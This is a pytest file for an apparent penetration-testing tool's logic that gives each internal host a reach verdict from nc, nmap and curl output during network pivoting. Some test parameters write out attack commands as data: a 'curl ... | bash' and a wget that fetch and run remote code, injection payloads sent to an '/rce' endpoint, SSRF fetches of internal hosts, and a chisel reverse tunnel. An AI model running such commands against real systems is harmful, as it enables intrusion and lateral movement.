"""Per-host reach verdicts (KEY=pivot-reach).

Defects covered:
  (a) the envelope deep-pivot hook applied ONE keyword-bag verdict (negatives checked first,
      so 'connection refused' / any 'timeout' line won) to EVERY targeted host, and matched
      hosts by raw substring ('10.0.0.1' in '10.0.0.12');
  (b) pivot(tunnel_scan)'s nmap parser tested 'tcp open' / 'host is up' against the WHOLE
      output, and nmap -sT -Pn prints 'Host is up' for every host → every host "reached".
"""
import json

import pytest

from core.session import host_reach
import core.session as scan_session
import core.wishlist as wl
from core import pivot
from core.session import surface_ledger as ledger
from mcp_server.pivot.reach import reach_verdicts


@pytest.fixture
def danger_session(tmp_path, monkeypatch):
    monkeypatch.setattr(scan_session, "_SESSION_FILE", tmp_path / "session.json")
    import core.steering as _steering
    monkeypatch.setattr(_steering, "_STEERING_FILE", tmp_path / "steering_queue.json")
    monkeypatch.setattr(wl, "_WISHLIST_FILE", tmp_path / "wishlist.json")
    import mcp_server.scan_engine.artifacts as _art
    monkeypatch.setattr(_art, "store_artifact", lambda tool, raw: f"{tool}_test")
    scan_session._current = None
    scan_session.start("http://perimeter.test:30081", depth="danger")
    yield
    scan_session._current = None


def _na():
    return scan_session.get()["surface_coverage"]["network-assess"]


class _R:
    summary = ""
    evidence: dict = {}


# ── (a) envelope hook ─────────────────────────────────────────────────────────

NC_LOOP_OUT = (
    "nc: connect to 10.9.0.1 port 6379 (tcp) failed: Connection refused\n"
    "Connection to 10.9.0.2 6379 port [tcp/redis] succeeded!\n"
    "nc: connect to 10.9.0.3 port 6379 (tcp) timed out: Operation now in progress\n"
)


def test_envelope_nc_loop_credits_each_host_individually(danger_session):
    import mcp_server.scan_engine.envelope as env
    pivot.promote_internal_hosts("pods 10.9.0.1 10.9.0.2 10.9.0.3 10.9.0.4")
    cmd = "for h in 10.9.0.1 10.9.0.2 10.9.0.3 10.9.0.4; do nc -zv -w2 $h 6379; done"
    env._deep_pivot_host_tracking("kali", _R(), {"command": cmd}, NC_LOOP_OUT)
    na = _na()
    # refused (a TCP RST) and succeeded both PROVE reach
    assert "10.9.0.1" in na.get("covered", [])
    assert "10.9.0.2" in na.get("covered", [])
    # only the timed-out host is a documented dead-end
    assert "10.9.0.3" in na.get("unreachable", [])
    assert "10.9.0.3" not in na.get("covered", [])
    # no line about .4 → unknown → NOT marked unreachable, still owed a scan
    assert "10.9.0.4" not in na.get("unreachable", [])
    assert "10.9.0.4" in host_reach.pending()


def test_envelope_host_match_is_word_bounded(danger_session):
    import mcp_server.scan_engine.envelope as env
    pivot.promote_internal_hosts("pods 10.0.0.1 and 10.0.0.12")
    out = "nc: connect to 10.0.0.12 port 80 (tcp) timed out: Operation now in progress\n"
    env._deep_pivot_host_tracking("kali", _R(), {"command": "nc -zv -w2 10.0.0.12 80"}, out)
    na = _na()
    assert "10.0.0.12" in na.get("unreachable", [])
    assert "10.0.0.1" not in na.get("unreachable", [])       # not matched via '10.0.0.1' ⊂ '10.0.0.12'
    assert "10.0.0.1" in host_reach.pending()


def test_envelope_single_host_refused_is_reached(danger_session):
    import mcp_server.scan_engine.envelope as env
    pivot.promote_internal_hosts("pod 10.8.0.5")
    out = "curl: (7) Failed to connect to 10.8.0.5 port 8080 after 1 ms: Connection refused\n"
    env._deep_pivot_host_tracking("kali", _R(), {"command": "curl http://10.8.0.5:8080/"}, out)
    assert "10.8.0.5" in _na().get("covered", [])


# ── (b) tunnel_scan nmap parsing ──────────────────────────────────────────────

NMAP_PN_OUT = """Starting Nmap 7.94 ( https://nmap.org )
Nmap scan report for 10.20.0.1
Host is up (0.010s latency).

PORT     STATE    SERVICE
22/tcp   open     ssh
6379/tcp filtered redis

Nmap scan report for 10.20.0.2
Host is up.

PORT     STATE    SERVICE
22/tcp   filtered ssh
6379/tcp filtered redis

Nmap scan report for 10.20.0.3
Host is up.
All 2 scanned ports on 10.20.0.3 are in ignored states.
Not shown: 2 filtered tcp ports (no-response)

Nmap done: 3 IP addresses (3 hosts up) scanned in 4.20 seconds
"""


async def test_tunnel_scan_credits_only_hosts_with_open_ports(danger_session, monkeypatch):
    from mcp_server.pivot_tools import pivot as pivot_tool

    async def fake_exec(command, timeout=600, proxy=None):
        return NMAP_PN_OUT

    monkeypatch.setattr("tools.kali_runner.exec_command", fake_exec)
    hosts = ["10.20.0.1", "10.20.0.2", "10.20.0.3"]
    pivot.promote_internal_hosts("pods " + " ".join(hosts))
    out = json.loads(await pivot_tool("tunnel_scan", options={
        "proxy": "socks5://127.0.0.1:1080", "hosts": hosts, "ports": [22, 6379]}))
    assert out["credited"]["reached"] == ["10.20.0.1"]
    assert sorted(out["credited"]["dead_end"]) == ["10.20.0.2", "10.20.0.3"]
    assert out["results"]["10.20.0.2"] == "dead_end"


# ── the verdict function itself ───────────────────────────────────────────────

def test_reach_verdicts_semantics():
    v = reach_verdicts(NC_LOOP_OUT, ["10.9.0.1", "10.9.0.2", "10.9.0.3", "10.9.0.4"])
    assert v == {"10.9.0.1": "reached", "10.9.0.2": "reached",
                 "10.9.0.3": "dead_end", "10.9.0.4": "unknown"}


def test_reach_verdicts_nmap_blocks_and_proxy_closed():
    out = ("Nmap scan report for 10.1.0.1\nHost is up.\nPORT STATE SERVICE\n80/tcp closed http\n"
           "Nmap scan report for 10.1.0.2\nHost is up.\n")
    assert reach_verdicts(out, ["10.1.0.1", "10.1.0.2"]) == {"10.1.0.1": "reached", "10.1.0.2": "unknown"}
    # over SOCKS a "closed" port is the proxy's synthetic refusal, not a target RST
    assert reach_verdicts(out, ["10.1.0.1"], proxied=True) == {"10.1.0.1": "unknown"}


def test_reach_verdicts_line_naming_several_hosts_is_unattributed():
    out = "for h in 10.2.0.1 10.2.0.2; do ...; done  # timed out\n"
    assert reach_verdicts(out, ["10.2.0.1", "10.2.0.2"]) == {"10.2.0.1": "unknown", "10.2.0.2": "unknown"}


def test_reach_verdicts_blind_recon_markers():
    out = "PIVOTREFUSED 10.3.0.1:22\nPIVOTTIMEOUT 10.3.0.2:22\nPIVOTOPEN 10.3.0.3:80\n"
    assert reach_verdicts(out, ["10.3.0.1", "10.3.0.2", "10.3.0.3"]) == {
        "10.3.0.1": "reached", "10.3.0.2": "dead_end", "10.3.0.3": "reached"}


async def test_tunnel_scan_dead_end_listed_before_reached_host_is_kept(danger_session, monkeypatch):
    """A dead-end host reported BEFORE the reached host in the same output must stay a
    dead-end (a new reach re-opens earlier unreachables, so crediting order matters)."""
    from mcp_server.pivot_tools import pivot as pivot_tool
    out_txt = ("Nmap scan report for 10.21.0.2\nHost is up.\nPORT STATE SERVICE\n22/tcp filtered ssh\n\n"
               "Nmap scan report for 10.21.0.1\nHost is up.\nPORT STATE SERVICE\n22/tcp open ssh\n")

    async def fake_exec(command, timeout=600, proxy=None):
        return out_txt

    monkeypatch.setattr("tools.kali_runner.exec_command", fake_exec)
    pivot.promote_internal_hosts("pods 10.21.0.2 10.21.0.1")
    out = json.loads(await pivot_tool("tunnel_scan", options={
        "proxy": "socks5://127.0.0.1:1080", "hosts": ["10.21.0.2", "10.21.0.1"], "ports": [22]}))
    assert out["credited"] == {"reached": ["10.21.0.1"], "dead_end": ["10.21.0.2"]}
    assert "10.21.0.2" in _na().get("unreachable", [])


# ── review round 2 ────────────────────────────────────────────────────────────

class _Naabu:
    def __init__(self, summary, evidence):
        self.summary = summary
        self.evidence = evidence


def test_single_host_port_scan_no_open_ports_is_dead_end(danger_session):
    """(1) exactly one host targeted + a port scan (naabu/nmap) with no open port and no
    error → attributable by construction → documented dead-end (no completion stall)."""
    import mcp_server.scan_engine.envelope as env
    pivot.promote_internal_hosts("pod 10.6.0.9")
    r = _Naabu("naabu: no open ports found", {"ports": [], "hosts": []})
    env._deep_pivot_host_tracking("naabu", r, {"host": "10.6.0.9"}, "")
    assert "10.6.0.9" in _na().get("unreachable", [])
    assert "10.6.0.9" not in _na().get("covered", [])


def test_single_host_port_scan_with_error_stays_unknown(danger_session):
    import mcp_server.scan_engine.envelope as env
    pivot.promote_internal_hosts("pod 10.6.0.10")
    r = _Naabu("naabu: no open ports found", {"ports": [], "hosts": []})
    env._deep_pivot_host_tracking("naabu", r, {"host": "10.6.0.10"},
                                  "[FTL] Could not run enumeration: permission denied\n")
    assert "10.6.0.10" not in _na().get("unreachable", [])
    assert "10.6.0.10" in host_reach.pending()


def test_multi_host_port_scan_no_output_stays_unknown():
    assert reach_verdicts("", ["10.6.1.1", "10.6.1.2"], port_scan=True) == {
        "10.6.1.1": "unknown", "10.6.1.2": "unknown"}
    assert reach_verdicts("", ["10.6.1.1"]) == {"10.6.1.1": "unknown"}   # not a port scan
    assert reach_verdicts("", ["10.6.1.1"], port_scan=True) == {"10.6.1.1": "dead_end"}


def test_nmap_ambiguous_and_unfiltered_states():
    """(2) 'unfiltered' (-sA RST) proves reach; 'open|filtered' / 'closed|filtered' are no
    evidence; only bare 'filtered' is negative."""
    def blk(state):
        return f"Nmap scan report for 10.7.0.1\nHost is up.\nPORT STATE SERVICE\n53/udp {state} domain\n"
    assert reach_verdicts(blk("unfiltered"), ["10.7.0.1"]) == {"10.7.0.1": "reached"}
    assert reach_verdicts(blk("open|filtered"), ["10.7.0.1"]) == {"10.7.0.1": "unknown"}
    assert reach_verdicts(blk("closed|filtered"), ["10.7.0.1"]) == {"10.7.0.1": "unknown"}
    assert reach_verdicts(blk("filtered"), ["10.7.0.1"]) == {"10.7.0.1": "dead_end"}


def test_nmap_host_is_up_without_pn_or_with_real_reason():
    """(3a) without -Pn, 'Host is up' is printed only for hosts that answered discovery."""
    sweep = ("Nmap scan report for 10.8.1.1\nHost is up (0.00030s latency).\n"
             "Nmap done: 2 IP addresses (1 host up) scanned in 1.2 seconds\n")
    hosts = ["10.8.1.1", "10.8.1.2"]
    assert reach_verdicts(sweep, hosts) == {"10.8.1.1": "unknown", "10.8.1.2": "unknown"}
    assert reach_verdicts(sweep, hosts, host_up_is_evidence=True) == {
        "10.8.1.1": "reached", "10.8.1.2": "unknown"}
    reason = "Nmap scan report for 10.8.1.1\nHost is up, received syn-ack (0.0010s latency).\n"
    assert reach_verdicts(reason, ["10.8.1.1"]) == {"10.8.1.1": "reached"}
    user_set = "Nmap scan report for 10.8.1.1\nHost is up, received user-set.\n"
    assert reach_verdicts(user_set, ["10.8.1.1"]) == {"10.8.1.1": "unknown"}


def test_envelope_nmap_ping_sweep_without_pn_credits_up_hosts(danger_session):
    import mcp_server.scan_engine.envelope as env
    pivot.promote_internal_hosts("pods 10.8.2.1 10.8.2.2")
    out = ("Nmap scan report for 10.8.2.1\nHost is up (0.00030s latency).\n"
           "Nmap done: 2 IP addresses (1 host up) scanned in 1.2 seconds\n")
    env._deep_pivot_host_tracking("kali", _R(), {"command": "nmap -sn 10.8.2.1 10.8.2.2"}, out)
    assert "10.8.2.1" in _na().get("covered", [])
    assert "10.8.2.2" in host_reach.pending()
    # the same output under -Pn is no evidence
    pivot.promote_internal_hosts("pods 10.8.3.1")
    out_pn = "Nmap scan report for 10.8.3.1\nHost is up.\n"
    env._deep_pivot_host_tracking("kali", _R(), {"command": "nmap -Pn -sT 10.8.3.1 10.8.3.9"}, out_pn)
    assert "10.8.3.1" not in _na().get("covered", [])


def test_envelope_structured_evidence_credits_named_hosts_multi_target(danger_session):
    """(3b) naabu evidence['hosts'] names the hosts with open ports — credit them even when
    several hosts were targeted."""
    import mcp_server.scan_engine.envelope as env
    pivot.promote_internal_hosts("pods 10.9.5.1 10.9.5.2")
    r = _Naabu("Found 1 open port(s): 80", {"ports": [80], "hosts": ["10.9.5.1"]})
    env._deep_pivot_host_tracking("naabu", r, {"host": "10.9.5.1,10.9.5.2"}, "")
    assert "10.9.5.1" in _na().get("covered", [])
    assert "10.9.5.2" not in _na().get("covered", [])
    assert "10.9.5.2" not in _na().get("unreachable", [])
    # ports entries carrying host/ip are credited too
    pivot.promote_internal_hosts("pods 10.9.6.1 10.9.6.2")
    r2 = _Naabu("", {"ports": [{"ip": "10.9.6.2", "port": 22}]})
    env._deep_pivot_host_tracking("naabu", r2, {"host": "10.9.6.1,10.9.6.2"}, "")
    assert "10.9.6.2" in _na().get("covered", [])
    assert "10.9.6.1" not in _na().get("covered", [])


def test_line_open_regex_ignores_failure_lines():
    """(4) 'failed to open socket to X' is not reach."""
    assert reach_verdicts("failed to open socket to 10.0.0.8\n", ["10.0.0.8"]) == {"10.0.0.8": "unknown"}
    assert reach_verdicts("error: could not open 10.0.0.8\n", ["10.0.0.8"]) == {"10.0.0.8": "unknown"}
    assert reach_verdicts("Discovered open port 80/tcp on 10.0.0.8\n", ["10.0.0.8"]) == {"10.0.0.8": "reached"}


def test_nmap_report_line_with_name_and_ip_credits_both():
    """(5) 'Nmap scan report for redis.internal (10.0.0.7)' with both targeted."""
    out = "Nmap scan report for redis.internal (10.0.0.7)\nHost is up.\nPORT STATE SERVICE\n6379/tcp open redis\n"
    assert reach_verdicts(out, ["redis.internal", "10.0.0.7"]) == {
        "redis.internal": "reached", "10.0.0.7": "reached"}


def test_deep_pivot_guidance_mentions_attributable_negative_evidence():
    from core.pivot import deep_pivot_guidance
    g = deep_pivot_guidance(["10.1.1.1"], reachable=True)
    assert "attributable negative evidence" in g
    assert "-Pn" in g


# ── recheck findings: false dead-ends introduced by the single-host port-scan rule ──

def test_timed_out_single_host_scan_is_not_a_dead_end(danger_session):
    """A kali nmap cut off by its time limit proves nothing: the host stays pending."""
    import mcp_server.scan_engine.envelope as env
    pivot.promote_internal_hosts("pod 10.6.1.5")
    out = ("⏱ Command exceeded its 600s timeout and was killed (partial output below).\n"
           "Starting Nmap 7.94 ( https://nmap.org )\n[partial — command timed out]\n")
    env._deep_pivot_host_tracking("kali", _R(), {"command": "nmap -Pn -sT 10.6.1.5"}, out)
    assert "10.6.1.5" not in _na().get("unreachable", [])
    assert "10.6.1.5" in host_reach.pending()


def test_scan_nmap_greppable_status_up_is_reach_not_dead_end(danger_session):
    """scan(tool='nmap') emits -oG with --open; a host that answered discovery but has no
    open port prints only 'Status: Up'. That is reach (discovery ran: no -Pn)."""
    import mcp_server.scan_engine.envelope as env
    pivot.promote_internal_hosts("pod 10.6.1.6")
    out = ("# Nmap 7.94 scan initiated as: nmap -oG - --open --top-ports 1000 10.6.1.6\n"
           "Host: 10.6.1.6 ()\tStatus: Up\n# Nmap done at x -- 1 IP address (1 host up) scanned\n")
    env._deep_pivot_host_tracking("nmap", _R(), {"host": "10.6.1.6", "flags": ""}, out)
    assert "10.6.1.6" in _na().get("covered", [])
    assert "10.6.1.6" not in _na().get("unreachable", [])


def test_scan_nmap_greppable_status_up_under_pn_is_unknown(danger_session):
    import mcp_server.scan_engine.envelope as env
    pivot.promote_internal_hosts("pod 10.6.1.7")
    out = "Host: 10.6.1.7 ()\tStatus: Up\n# Nmap done -- 1 IP address (1 host up)\n"
    env._deep_pivot_host_tracking("nmap", _R(), {"host": "10.6.1.7", "flags": "-PN"}, out)
    assert "10.6.1.7" not in _na().get("covered", [])
    assert "10.6.1.7" not in _na().get("unreachable", [])


def test_proxychains_scan_closed_ports_and_silence_prove_nothing(danger_session):
    import mcp_server.scan_engine.envelope as env
    pivot.promote_internal_hosts("pods 10.6.1.8 10.6.1.9")
    closed = ("Nmap scan report for 10.6.1.8\nHost is up.\nNot shown: 999 closed tcp ports\n"
              "Nmap done: 1 IP address (1 host up)\n")
    env._deep_pivot_host_tracking("kali", _R(), {"command": "proxychains4 -q nmap -sT 10.6.1.8"}, closed)
    assert "10.6.1.8" not in _na().get("covered", [])
    env._deep_pivot_host_tracking("kali", _R(), {"command": "naabu -host 10.6.1.9", "proxy": "socks5://127.0.0.1:1080"}, "")
    assert "10.6.1.9" not in _na().get("unreachable", [])


def test_reach_verdicts_greppable_status_down_is_dead_end():
    assert reach_verdicts("Host: 10.6.2.1 ()\tStatus: Down\n", ["10.6.2.1", "10.6.2.2"]) == {
        "10.6.2.1": "dead_end", "10.6.2.2": "unknown"}


# ── a host that is only MENTIONED was never contacted ───────────────────────────────────

def _http(body, url="http://perimeter.test:30081/.env", status=200):
    import mcp_server.scan_engine.envelope as env
    from mcp_server.scan_engine.summarizers import summarize
    raw = json.dumps({"status": status, "headers": {}, "body": body})
    ctx = {"url": url, "method": "GET"}
    env._deep_pivot_host_tracking("http_request", summarize("http_request", raw, ctx), ctx, raw)


@pytest.mark.parametrize("status, body", [
    (200, "REDIS_HOST=10.9.0.5"),
    (500, "connect ECONNREFUSED 10.9.0.5:6379"),
    (500, "dial tcp 10.9.0.5:6379: i/o timeout"),
])
@pytest.mark.parametrize("url", ["http://perimeter.test:30081/.env",
                                 "http://perimeter.test:30081/fetch?u=http://10.9.0.5/"])
def test_response_that_mentions_an_internal_host_proves_nothing(danger_session, status, body, url):
    _http(body, url, status)
    assert "10.9.0.5" in _na()["discovered"]
    assert "10.9.0.5" not in _na().get("covered", [])
    assert "10.9.0.5" not in _na().get("unreachable", [])
    assert host_reach.pending() == ["10.9.0.5"]


def test_http_request_to_the_internal_host_itself_is_reach(danger_session):
    pivot.promote_internal_hosts("pod 10.9.0.5")
    _http("ok", "http://10.9.0.5:8080/")
    assert "10.9.0.5" in _na()["covered"]


@pytest.mark.parametrize("command", [
    "curl -s http://perimeter.test:30081/.env",
    "curl -s 'http://perimeter.test:30081/fetch?u=http://10.9.0.5:6379/'",
    "curl -s -d 'u=http://10.9.0.5:6379/' http://perimeter.test:30081/fetch",
])
def test_kali_fetch_of_the_public_target_is_not_reach(danger_session, command):
    import mcp_server.scan_engine.envelope as env
    pivot.promote_internal_hosts("pod 10.9.0.5")

    class R:
        summary, evidence = "200 ok", {"status": 200}
    env._deep_pivot_host_tracking("kali", R(), {"command": command},
                                  "HTTP/1.1 200 OK\n\nconnect ECONNREFUSED 10.9.0.5:6379\n")
    assert "10.9.0.5" not in _na().get("covered", [])


def test_loop_over_a_variable_still_credits_hosts_from_the_output(danger_session):
    import mcp_server.scan_engine.envelope as env
    pivot.promote_internal_hosts("pods 10.9.0.1 10.9.0.2 10.9.0.3")
    env._deep_pivot_host_tracking(
        "kali", _R(), {"command": "for i in 1 2 3; do nc -zv -w2 10.9.0.$i 6379; done"}, NC_LOOP_OUT)
    assert set(_na()["covered"]) == {"10.9.0.1", "10.9.0.2"}
    assert _na()["unreachable"] == ["10.9.0.3"]
    curl = "curl: (7) Failed to connect to 10.9.0.3 port 80 after 1 ms: Connection refused\n"
    env._deep_pivot_host_tracking(
        "kali", _R(), {"command": "for i in 3; do curl http://10.9.0.$i/; done"}, curl)
    assert "10.9.0.3" in _na()["covered"]


@pytest.mark.parametrize("command", [
    "proxychains4 -q nc -zv 10.9.0.5 6379",
    "for h in 10.9.0.5; do proxychains nc -zv $h 6379; done",
])
def test_refused_through_a_proxy_is_not_reach(danger_session, command):
    import mcp_server.scan_engine.envelope as env
    pivot.promote_internal_hosts("pod 10.9.0.5")
    env._deep_pivot_host_tracking("kali", _R(), {"command": command},
                                  "nc: connect to 10.9.0.5 port 6379 (tcp) failed: Connection refused\n")
    assert "10.9.0.5" not in _na().get("covered", [])


def test_status_agrees_with_completion_when_every_host_is_a_dead_end(danger_session):
    from mcp_server.session_tools.status import _add_status_uncovered_surface
    pivot.promote_internal_hosts("pod 10.9.0.5")
    result = {}
    _add_status_uncovered_surface(result)
    assert result["uncovered_surface"]["blocks_completion"] is True
    host_reach.credit({"10.9.0.5": "dead_end"})
    result = {}
    _add_status_uncovered_surface(result)
    assert host_reach.pending() == []
    assert not result.get("uncovered_surface", {}).get("blocks_completion")


# ── which output counts as probe output (mcp_server.pivot.command) ───────────────────────

def _kali(command, out):
    import mcp_server.scan_engine.envelope as env
    pivot.promote_internal_hosts("pods 10.9.0.5 10.9.0.6")
    env._deep_pivot_host_tracking("kali", _R(), {"command": command}, out)
    return set(_na().get("covered", [])), set(_na().get("unreachable", []))


_LOOP_OUT = "10.9.0.5 open\n10.9.0.6 timeout\n"


@pytest.mark.parametrize("command, out", [
    ('for h in 10.9.0.5 10.9.0.6; do curl -s -m3 -o /dev/null http://$h/ && echo "$h open" || echo "$h timeout"; done',
     _LOOP_OUT),
    ("curl -s http://10.10.14.2/sweep.sh | bash", _LOOP_OUT),
    ("wget -q http://10.10.14.2/fscan -O /tmp/f; /tmp/f -h 10.9.0.0/24", _LOOP_OUT),
    ("curl -sO http://10.10.14.2/sweep.py; python3 sweep.py 10.9.0.0/24", _LOOP_OUT),
    ("ssh u@pivot 'for i in 5 6; do curl -s http://10.9.0.$i/ && echo 10.9.0.$i open; done'", _LOOP_OUT),
    ('for i in 5 6; do echo "10.9.0.$i: $(curl -sS -m3 http://10.9.0.$i/ 2>&1)"; done',
     "10.9.0.5: curl: (7) Failed to connect to 10.9.0.5 port 80: Connection refused\n"
     "10.9.0.6: curl: (28) Connection timed out after 3001 ms\n"),
    ("for i in 5 6; do curl http://10.9.0.$i/; done",
     "  0  0 --:--:--  0curl: (7) Failed to connect to 10.9.0.5 port 80: Connection refused\n"
     "curl: (28) Failed to connect to 10.9.0.6 port 80: Connection timed out\n"),
    ("curl -s 'http://perimeter.test/rce?c=for+i+in+5+6;do+(echo>%2Fdev%2Ftcp%2F10.9.0.$i%2F80);done'", _LOOP_OUT),
    ("curl -s http://perimeter.test/rce --data-urlencode 'cmd=sh /tmp/sweep.sh'", _LOOP_OUT),
    ("curl -s http://perimeter.test/rce --data-urlencode 'cmd=python3 /tmp/scan.py 10.9.0.0/24'", _LOOP_OUT),
])
def test_real_probe_output_is_credited_per_host(danger_session, command, out):
    assert _kali(command, out) == ({"10.9.0.5"}, {"10.9.0.6"})


@pytest.mark.parametrize("command", [
    "curl -s http://perimeter.test/fetch -F 'url=http://10.9.0.5/'",
    "curl -s http://perimeter.test/fetch --json '{\"url\":\"http://10.9.0.5/\"}'",
    "curl -s http://perimeter.test/fetch -d'url=http://10.9.0.5/'",
    "curl -sid 'url=http://10.9.0.5/' http://perimeter.test/fetch",
    'curl -s http://perimeter.test/fetch -d "{\\"url\\": \\"http://10.9.0.5/\\"}"',
    "wget -qO- --post-data='url=http://10.9.0.5/' http://perimeter.test/fetch",
    "curl -s http://perimeter.test/proxy/http://10.9.0.5/",
    "curl -si http://perimeter.test/api/ping",
    "curl -s http://perimeter.test/.env | grep -i redis | head -5",
    "curl -s http://perimeter.test/x | python3 -m json.tool",
    "echo '== env =='; curl -s http://perimeter.test/.env",
    "curl -s http://perimeter.test/fetch \\\n -H 'X: 1' \\\n -d '{\"url\":\"http://10.9.0.5/\"}'",
    "# look for leaks\ncurl -s http://perimeter.test/.env",
    "cat > /tmp/b <<'EOF'\nnc -zv\nEOF\ncurl -s -d @/tmp/b http://perimeter.test/x",
    'for p in .env debug; do echo "== $p"; curl -s http://perimeter.test/$p; done',
    'curl -s http://perimeter.test/debug; echo "rc=$?"; ls /tmp',
    'for u in http://10.9.0.5:80 http://10.9.0.5:6379; do curl -s "http://perimeter.test/fetch?u=$u"; done',
])
@pytest.mark.parametrize("body", ["connect ECONNREFUSED 10.9.0.5:80", "dial tcp 10.9.0.5:80: i/o timeout"])
def test_response_body_of_a_fetch_proves_nothing(danger_session, command, body):
    assert _kali(command, body + "\n") == (set(), set())


@pytest.mark.parametrize("command", [
    "curl -s -m 3 -o /dev/null http://10.9.0.5/", "curl -sH 'X: 1' --url http://10.9.0.5/",
    "curl -s --connect-to ::10.9.0.5:80 http://app.internal/",
    "curl -s --resolve app.internal:80:10.9.0.5 http://app.internal/"])
def test_fetch_of_the_host_itself_is_judged(danger_session, command):
    line = "curl: (7) Failed to connect to 10.9.0.5 port 80: Connection refused\n"
    assert _kali(command, line)[0] == {"10.9.0.5"}


def test_http_request_carrying_a_probe_to_a_foothold(danger_session):
    import mcp_server.scan_engine.envelope as env
    pivot.promote_internal_hosts("pod 10.9.0.5")
    raw = json.dumps({"status": 200, "headers": {}, "body":
                      "x\nConnection to 10.9.0.5 80 port [tcp/http] succeeded!\n"})
    env._deep_pivot_host_tracking("http_request", _R(), {
        "url": "http://perimeter.test/rce", "method": "POST", "body": "cmd=nc -zv 10.9.0.5 80"}, raw)
    assert "10.9.0.5" in _na()["covered"]


def test_chisel_server_option_does_not_proxy_the_probe(danger_session):
    assert _kali("chisel server -p 8000 --reverse --socks5 & nc -zv 10.9.0.5 80",
                 "nc: connect to 10.9.0.5 port 80 (tcp) failed: Connection refused\n")[0] == {"10.9.0.5"}


@pytest.mark.parametrize("sent", [{"body": "cmd=curl -sv http://10.9.0.5/ 2>&1"},
                                  {"url": "http://perimeter.test/rce?cmd=curl+-v+http://10.9.0.5/"}])
def test_http_request_carrying_a_curl_to_a_foothold(danger_session, sent):
    import mcp_server.scan_engine.envelope as env
    pivot.promote_internal_hosts("pods 10.9.0.5 10.9.0.6")
    raw = json.dumps({"status": 200, "headers": {}, "body":
                      "* Connected to 10.9.0.5 (10.9.0.5) port 80\nconnect ECONNREFUSED 10.9.0.6:80\n"})
    env._deep_pivot_host_tracking("http_request", _R(), {"url": "http://perimeter.test/rce", **sent}, raw)
    assert _na()["covered"] == ["10.9.0.5"]


@pytest.mark.parametrize("command", ["echo " + "4f" * 100_000 + " | xxd -r -p > /tmp/x",
                                     "echo " + "a/" * 50_000, "echo " + "'\"" * 20_000,
                                     "cat <<A\n" * 2_000, "a.b-" * 40_000],
                         ids=["hex", "path", "quotes", "heredocs", "dotted"])
def test_long_commands_are_analysed_quickly(command):
    import time
    from mcp_server.pivot.command import describe
    start = time.process_time()
    describe("kali", {"command": command}, "x")
    assert time.process_time() - start < 1


# ── what curl reports about the host it fetched ──────────────────────────────

def _judge(command, out, hosts=("10.0.0.1", "10.0.0.2")):
    from mcp_server.pivot.reach import observe
    return observe("kali", {"command": command}, _R(), out, hosts)


@pytest.mark.parametrize("command, out, verdict", [
    ("curl -i http://10.0.0.1/", "HTTP/1.1 200 OK\r\nServer: x\r\n\r\nhi", "reached"),
    ("curl -skI https://10.0.0.1:8443/", "HTTP/2 403\n", "reached"),
    ("curl -sv http://10.0.0.1/ 2>&1", "< HTTP/1.1 500 Internal Server Error", "reached"),
    ("curl -s -o /dev/null -w '%{http_code}' http://10.0.0.1/", "404", "reached"),
    ("curl -s -w '\\n%{http_code}\\n' http://10.0.0.1/", "<html>2026</html>\n200", "reached"),
    ('curl -skw "code=%{response_code} t=%{time_total}\\n" http://10.0.0.1/', "code=302 t=0.01", "reached"),
    ("curl -s -o /dev/null -w '%{http_code}' http://10.0.0.1/", "000", "unknown"),
    ("curl -m 3 http://10.0.0.1/", "curl: (28) Connection timed out after 3001 milliseconds", "dead_end"),
    ("curl -m 3 http://10.0.0.1/", "curl: (28) Operation timed out after 3001 milliseconds", "unknown"),
    ("curl http://10.0.0.1/", "curl: (52) Empty reply from server", "reached"),
    ("curl -s -o /dev/null -w '%{http_code}' http://10.0.0.1/ 2>/dev/null > code.txt", "200", "reached"),
    ("curl -X POST -i http://10.0.0.1/", "HTTP/1.1 502 Bad Gateway", "reached"),
    # a proxy may have produced these itself
    ("curl -skx 127.0.0.1:8080 http://10.0.0.1/", "curl: (7) Failed to connect to 10.0.0.1: Connection refused", "unknown"),
    ("curl -x http://127.0.0.1:8080 -i http://10.0.0.1/", "HTTP/1.1 502 Bad Gateway", "unknown"),
    ("curl -x http://127.0.0.1:8080 -v https://10.0.0.1/", "< HTTP/1.1 200 Connection established", "unknown"),
    ("curl --socks5 127.0.0.1:1080 -i http://10.0.0.1/", "HTTP/1.1 200 OK", "reached"),
    ("httpx -u http://10.0.0.1", "http://10.0.0.1 [\x1b[32m200\x1b[0m] [nginx]", "reached"),
])
def test_what_a_fetch_reports_is_about_the_host_it_fetched(command, out, verdict):
    assert _judge(command, out) == {"10.0.0.1": verdict}


def test_a_loop_is_judged_per_line():
    loop = "for h in 10.0.0.1 10.0.0.2; do curl -s -o /dev/null -w \"$h %{http_code}\\n\" http://$h/; done"
    assert _judge(loop, "10.0.0.1 200\n10.0.0.2 000\n") == {"10.0.0.1": "reached", "10.0.0.2": "unknown"}
    bare = "for h in 10.0.0.1 10.0.0.2; do curl -sI http://$h/; done"        # whose answer is it?
    assert _judge(bare, "HTTP/1.1 200 OK") == {"10.0.0.1": "unknown", "10.0.0.2": "unknown"}


@pytest.mark.parametrize("command", [
    "curl -i 'http://public.test/fetch?url=http://10.0.0.1/'",
    "curl -i http://public.test/ -H 'Host: 10.0.0.1'",
])
def test_the_status_of_another_host_is_not_credited(command):
    assert _judge(command, "HTTP/1.1 200 OK\n\n10.0.0.1 200") == {}
    both = "curl -i http://public.test/ http://10.0.0.1/"
    assert _judge(both, "HTTP/1.1 200 OK") == {"10.0.0.1": "unknown"}
